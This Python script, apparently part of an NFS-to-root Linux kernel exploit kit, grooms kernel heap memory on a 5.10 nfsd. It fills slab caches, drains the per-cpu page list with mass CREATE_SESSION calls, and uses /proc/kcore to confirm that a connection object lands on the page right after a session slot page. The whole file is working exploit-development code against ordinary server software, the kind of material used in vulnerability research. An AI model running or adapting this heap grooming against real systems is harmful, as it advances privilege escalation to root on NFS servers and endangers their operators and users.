#!/usr/bin/env python3
"""probe_drain.py -- pcp-drain grooming: is the conn page slot_page+1?

Model (mm/page_alloc.c 5.10): an order-0 allocation pops the per-cpu pcp
list; when it is empty, rmqueue_bulk() refills it with ~63 pages in ascending
physical order and each subsequent pop is +1.  So after allocating a few
hundred fresh order-0 pages in one burst (no frees in between), a
CREATE_SESSION's three page requests (session struct, slot page, conn) are
consecutive pops and should be physically adjacent.

Steps: warm transient caches, fill kmalloc-96/64 to a page boundary, drain
the pcp with many 42-slot sessions (no teardown), then one victim session;
report the page delta with the /proc/kcore oracle.

usage: sudo python3 probe_drain.py [host] [port] [drain-sessions]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402
from probe_adj import SE_SESSIONID, SE_CONNS, SE_SLOTS, scan   # noqa: E402
from probe_fresh import find_session, kc_conn_ok  # noqa: E402

VSLOTS = 42


def slabs(name):
    try:
        with open("/sys/kernel/slab/%s/slabs" % name) as fh:
            return int(fh.read().split()[0])
    except OSError:
        return -1


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    drain = int(sys.argv[3]) if len(sys.argv) > 3 else 150

    nf = F.NFS(host, port)
    owner = b"drain-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    r = nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 1)]))
    st, ops = F.walk(r)
    carrier = r[ops[0][2]:ops[0][2] + 16]
    cs = [0]
    sq = [0]

    def nextcs():
        cs[0] += 1
        return cs[0]

    def new_session(sl, conn=None):
        c = conn or nf
        r = c.call(F.compound(b"", [F.create_session(clid, nextcs(), F.CACHED, sl)]))
        st, o = F.walk(r)
        if not o or o[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) failed (%s)" % (sl, st))
        return r[o[0][2]:o[0][2] + 16]

    # warm the per-request transient caches on the main connection
    for i in range(6):
        sq[0] += 1
        nf.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))

    # 1) kmalloc-96 to a page boundary: 1 slot to hit a fresh slab, +41 to fill
    prev = slabs("kmalloc-96")
    for _ in range(3 * 42):
        new_session(1)
        cur = slabs("kmalloc-96")
        if cur > prev:
            break
        prev = cur
    for _ in range(41):
        new_session(1)
    print("[*] kmalloc-96 filled to boundary (slabs=%d)" % slabs("kmalloc-96"))

    # 2) kmalloc-64 to a page boundary with conn-only sprays (1 conn each)
    socks = []
    prev = slabs("kmalloc-64")
    for _ in range(3 * 64):
        s = F.NFS(host, port)
        sq[0] += 1
        rr = s.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))
        st, o = F.walk(rr)
        if st != 0 or not o or o[0][1]:
            print("[!] conn spray failed (%s)" % (st,))
            s.s.close()
            break
        socks.append(s)
        cur = slabs("kmalloc-64")
        if cur > prev:
            break
        prev = cur
    for _ in range(63):
        s = F.NFS(host, port)
        sq[0] += 1
        rr = s.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))
        st, o = F.walk(rr)
        if st != 0 or not o or o[0][1]:
            break
        socks.append(s)
    print("[*] kmalloc-64 filled to boundary (slabs=%d, socks=%d)"
          % (slabs("kmalloc-64"), len(socks)))

    # 3) drain the pcp with many 42-slot sessions (pages are never freed)
    s96, s64 = slabs("kmalloc-96"), slabs("kmalloc-64")
    for _ in range(drain):
        new_session(VSLOTS)
    print("[*] drained with %d sessions: kmalloc-96 %+d slabs, kmalloc-64 %+d"
          % (drain, slabs("kmalloc-96") - s96, slabs("kmalloc-64") - s64))

    # 3b) align kmalloc-64 exactly: one conn per new transport
    def conn1():
        s = F.NFS(host, port)
        sq[0] += 1
        rr = s.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))
        st, o = F.walk(rr)
        if st != 0 or not o or o[0][1]:
            s.s.close()
            return False
        socks.append(s)
        return True

    prev = slabs("kmalloc-64")
    for _ in range(64 * 8):
        if not conn1():
            print("[!] conn1 failed while aligning"); break
        cur = slabs("kmalloc-64")
        if cur > prev:
            break
        prev = cur
    for _ in range(63):
        if not conn1():
            break
    print("[*] kmalloc-64 aligned (slabs=%d, socks=%d)"
          % (slabs("kmalloc-64"), len(socks)))

    # 4) hunt: each 42-slot session consumes exactly one kmalloc-96 page; the
    # conn consumes a kmalloc-64 object and only every ~64th session forces a
    # fresh kmalloc-64 page.  When that happens in the same call, the conn page
    # is the next pcp pop after the slot page -> delta should be +1.
    kc = KCore()
    checked = 0
    for it in range(int(os.environ.get("NG_HUNT", "200"))):
        before64 = slabs("kmalloc-64")
        sid = new_session(VSLOTS)
        fresh64 = slabs("kmalloc-64") - before64
        if fresh64 <= 0:
            continue
        checked += 1
        sess, head, _ = find_session(kc, sid)
        if sess is None:
            print("    it=%d fresh64=%d session not found" % (it, fresh64))
            continue
        slots = [struct.unpack("<Q", kc.read(sess + SE_SLOTS + 8 * i, 8))[0]
                 for i in range(VSLOTS)]
        pages = sorted(set(p & ~0xfff for p in slots))
        delta = ((head >> 12) - (max(pages) >> 12)) if head > 0xffff800000000000 else None
        print("    it=%d fresh64=%d pages=%s conn=%#x delta=%s"
              % (it, fresh64, ",".join("%#x" % p for p in pages), head, delta))
        if delta == 1:
            nxt = max(pages) + 0x1000
            raw = kc.read(nxt, 0x1000)
            conns = sum(1 for o in range(0, 0x1000, 0x40)
                        if kc_conn_ok(raw[o:o + 0x40]))
            print("[+] ADJACENCY after %d candidates: conn page %#x, %d conn-like, %d nonzero"
                  % (checked, head & ~0xfff, conns, sum(1 for b in raw if b)))
            return 0
    print("[!] no +1 candidate in %d fresh-conn events" % checked)
    return 5


if __name__ == "__main__":
    sys.exit(main())
